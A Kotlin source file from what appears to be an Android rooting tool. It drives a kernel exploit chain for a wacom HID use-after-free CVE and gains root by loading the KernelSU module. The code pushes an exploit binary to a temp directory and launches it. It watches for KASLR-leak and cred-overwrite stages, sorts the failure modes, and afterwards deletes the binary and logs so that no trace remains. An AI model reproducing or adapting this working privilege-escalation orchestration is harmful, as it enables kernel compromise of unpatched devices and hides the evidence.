package com.fj.lkyrt.core

import android.content.Context
import kotlin.concurrent.thread

/**
 * CVE-2026-99491（wacom HID 兄弟设备 UAF）通道。
 *
 * 我们只把它当作一条"漏洞链引擎"，编排逻辑全部自己写：
 * 单实例守卫、一次性锁、ksud/ko 预置、心跳判活、失败分类，都是我们自己的。
 * 二进制本身挂在 assets/exp61258 下，按 PYB110_* 环境变量 + 预置文件驱动。
 */
object Chain99491 {

    const val BIN_NAME = "lkyrt_w61"
    const val BIN_PATH = Device.TMP + "/" + BIN_NAME
    const val RUN_LOG = Device.TMP + "/w61_run.log"
    const val KO_PATH = Device.TMP + "/ksu.ko"
    const val KSUD_STAGE = Device.TMP + "/.lkyrt_w61_ksud"
    const val MARK_PREFIX = Device.TMP + "/.lkyrt_w61_mark_"
    const val EXEC_LOG = Device.TMP + "/.lkyrt_exec.log"

    private const val TIMEOUT_SEC = 200

    /** 按内核选载荷；asset 由 [KernelCompat] 给出 */
    fun readBin(ctx: Context, asset: String = "exp61258"): ByteArray =
        ctx.assets.open(asset).use { it.readBytes() }

    /** 复位：杀掉可能残留的实例，清掉 trace 实例 */
    private fun reset(ch: ShellChannel) {
        ch.exec(
            "killall -9 " + BIN_NAME + " 2>/dev/null; " +
                "killall -9 shark_g7dd 2>/dev/null; " +
                "killall -9 exp61258 exp653286 exp61258_gdf8 2>/dev/null; " +
                "rm -rf /sys/kernel/tracing/instances/rd 2>/dev/null; true",
            20
        )
    }

    /**
     * 跑一次 99491。返回 true 表示内核模块已加载（su 还要另外验）。
     */
    fun run(
        ctx: Context,
        ch: ShellChannel,
        beat: (String) -> Unit,
        profile: KernelCompat.Profile
    ): Boolean {
        // ---- 0. 已有模块就直接算成 ----
        if (ch.exec("grep -q '^kernelsu ' /proc/modules 2>/dev/null && echo LIVE", 15)
                .out.contains("LIVE")
        ) {
            LogBus.log("[w61] 内核模块已经在位，跳过漏洞链")
            return true
        }

        reset(ch)
        LogBus.debug("[w61] 已清理残留实例")

        // ---- 1. 一次性锁（防止同一开机会话里二次 plant 把内核打崩）----
        val bootId = ch.exec("cat /proc/sys/kernel/random/boot_id 2>/dev/null", 10)
            .out.trim().take(8).ifBlank { "unknown" }
        val mark = MARK_PREFIX + bootId
        if (ch.exec("[ -f " + shQuote(mark) + " ] && echo LOCKED || echo FREE", 10)
                .out.contains("LOCKED")
        ) {
            LogBus.err("[w61] 本次开机已经跑过一次了 —— 再跑一次有内核崩溃风险，建议重启手机后再试")
            return false
        }

        // ---- 2. 推载荷（按内核选）----
        val asset = profile.build?.asset ?: "exp61258"
        val bin = readBin(ctx, asset)
        if (!Pusher.push(ch, BIN_PATH, bin)) {
            LogBus.err("[w61] 载荷推送失败（通道不稳，重点一次即可，不用重启）")
            return false
        }
        ch.exec("chmod 755 " + shQuote(BIN_PATH), 20)
        LogBus.log("[w61] 载荷就位 " + asset + " " + bin.size + "B")

        // ---- 3. 预置 ko 与 ksud ----
        val koCmd = "cd " + Device.TMP + " && " + Device.KSUD_PATH +
            " debug extract-binary " + profile.kmi + "_kernelsu.ko " + KO_PATH +
            " >/dev/null 2>&1; wc -c < " + KO_PATH + " 2>/dev/null"
        val koSize = ch.exec(koCmd, 90).out.trim().lineSequence()
            .lastOrNull { it.trim().isNotEmpty() }?.trim()?.toLongOrNull() ?: -1L
        if (koSize < 100_000L) {
            LogBus.err("[w61] 抽内核模块失败（得到 " + koSize + "B），重装 Nova 再试")
            return false
        }
        LogBus.debug("[w61] 预置模块 " + koSize + "B")

        val stage = ch.exec(
            "cp -f " + shQuote(Device.KSUD_PATH) + " " + shQuote(KSUD_STAGE) +
                " && chmod 755 " + shQuote(KSUD_STAGE) + " && echo STAGED", 30
        )
        if (!stage.out.contains("STAGED")) {
            LogBus.err("[w61] 预置 ksud 失败：" + stage.out.trim().take(120))
            return false
        }
        ch.exec("chmod 644 " + shQuote(KO_PATH), 10)

        // ---- 4. 落锁 + 启动 ----
        ch.exec(": > " + shQuote(mark), 10)
        val launch = "cd " + Device.TMP + " && rm -f " + RUN_LOG + " && " +
            "PYB110_KSUD=" + shQuote(KSUD_STAGE) + " " +
            "PYB110_KMI=" + profile.kmi + " " +
            "PYB110_MANAGER=" + Device.NOVA_PKG + " " +
            "setsid ./" + BIN_NAME + " run > " + RUN_LOG + " 2>&1 < /dev/null & echo LAUNCHED"
        val lr = ch.exec(launch, 30)
        if (!lr.out.contains("LAUNCHED")) {
            LogBus.err("[w61] 启动失败：" + lr.out.trim().take(160))
            return false
        }
        LogBus.ok("[w61] 漏洞链已启动（正常 8–20 秒，permissive 窗口约 5 秒）")

        // ---- 5. 等结果（带心跳判活）----
        val t0 = System.currentTimeMillis()
        var lastTail = ""
        var lastExec = ""
        var lastGrow = t0
        var lastBeat = 0L
        var hbSeen = 0
        var released = false
        while (true) {
            Thread.sleep(1200)
            val tail = ch.exec("tail -6 " + RUN_LOG + " 2>/dev/null", 15).out
            val now = System.currentTimeMillis()
            val el = (now - t0) / 1000
            if (tail.isNotBlank() && tail != lastTail) {
                lastTail = tail
                lastGrow = now
                tail.trim().lines().filter { it.isNotBlank() }.forEach { line ->
                    if (line.startsWith("HB ")) {
                        hbSeen++
                    } else {
                        LogBus.debug("[w61] " + el + "s · " + line.take(120))
                    }
                }
                if (hbSeen > 0) {
                    beat("引擎运行中 " + el + "s，已收到 " + hbSeen + " 次心跳")
                }
            }
            // 打完补丁后引擎会把控制权交给 ksud late-load，所以成功标记可能不在引擎日志里，
            // 直接看 /proc/modules 更可靠；顺带把 ksud 自己的输出（.lkyrt_exec.log）读出来。
            val modLive = ch.exec("grep -q '^kernelsu ' /proc/modules && echo M || echo N", 12)
                .out.contains("M")
            val exLog = ch.exec("tail -3 " + shQuote(EXEC_LOG) + " 2>/dev/null", 12).out.trim()
            if (exLog.isNotBlank() && exLog != lastExec) {
                lastExec = exLog
                exLog.lines().filter { it.isNotBlank() }.forEach { LogBus.debug("[ksud] " + it.take(120)) }
            }
            when {
                modLive || tail.contains("module_live=1") || tail.contains("[f] fast rc=0") -> {
                    LogBus.ok("[w61] 模块已加载 ✓")
                    return true
                }
                tail.contains("[-] no slide") -> {
                    LogBus.err("[w61] KASLR 泄漏失败（可能被别的 trace 工具抢占了采样），重启后再试")
                    return false
                }
                tail.contains("[-] no cred") || tail.contains("[-] cred") -> {
                    LogBus.err("[w61] 没找到 cred（tracefs 采样被干扰），重启后再试")
                    return false
                }
                tail.contains("slide leak failed") -> {
                    LogBus.err("[w61] slide 泄漏失败，重启后再试")
                    return false
                }
                tail.contains("KO extract failed") -> {
                    LogBus.err("[w61] 引擎内部抽模块失败，重装 Nova 后再试")
                    return false
                }
            }
            // 进程没了就算失败；但如果已经交给 ksud late-load，引擎本体会消失，属正常
            val alive = ch.exec(
                "pgrep -f " + shQuote(BIN_NAME) + " >/dev/null 2>&1 && echo A || " +
                    "(pgrep -f late-load >/dev/null 2>&1 && echo A || echo D)", 12
            ).out.contains("A")
            if (!alive && now - lastGrow > 6000) {
                LogBus.err("[w61] 引擎进程已退出且没有成功标记（多半是崩溃或被拦），重启后再试")
                return false
            }
            if (!released) {
                released = true
            }
            if (now - lastBeat >= 8000) {
                lastBeat = now
                val idle = (now - lastGrow) / 1000
                val msg = when {
                    idle < 8 -> "已运行 " + el + "s，引擎在正常输出"
                    idle < 30 -> "已运行 " + el + "s，" + idle + "s 没新输出 —— 还在跑"
                    idle < 70 -> "已运行 " + el + "s，" + idle + "s 安静 —— 继续等，别退出"
                    else -> "已运行 " + el + "s，" + idle + "s 完全没动静 —— 多半卡住了，等它超时后重启手机再试"
                }
                beat(msg)
            }
            if (el > TIMEOUT_SEC) {
                LogBus.err("[w61] " + TIMEOUT_SEC + " 秒没有结果，判定失败（请重启手机后再试）")
                return false
            }
        }
    }

    /** 收尾清理：成功之后把引擎和预置文件删掉，不留痕 */
    fun cleanup(ch: ShellChannel) {
        thread(name = "w61-cleanup") {
            try {
                ch.exec(
                    "rm -f " + shQuote(BIN_PATH) + " " + shQuote(RUN_LOG) + " " +
                        shQuote(KO_PATH) + " " + shQuote(KSUD_STAGE) + " " +
                        shQuote(EXEC_LOG) + " 2>/dev/null; true",
                    30
                )
            } catch (_: Throwable) {
            }
        }
    }
}